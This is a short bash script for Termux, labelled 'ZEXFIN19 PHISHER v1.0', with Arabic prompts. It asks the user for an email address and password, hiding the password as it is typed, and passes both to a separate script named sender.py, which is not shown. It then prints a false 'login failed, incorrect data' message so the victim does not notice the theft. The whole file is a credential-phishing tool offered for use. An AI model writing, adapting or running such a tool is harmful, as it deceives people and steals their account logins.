#!/data/data/com.termux/files/usr/bin/bash
clear
echo "========================================"
echo "         ZEXFIN19 PHISHER v1.0"
echo "========================================"
echo ""
read -p "📧 البريد الإلكتروني: " email
read -sp "🔑 كلمة المرور: " pass
echo ""
python3 sender.py "$email" "$pass"
echo ""
echo "[-] فشل تسجيل الدخول - بيانات غير صحيحة"
read -p "اضغط Enter للخروج..."
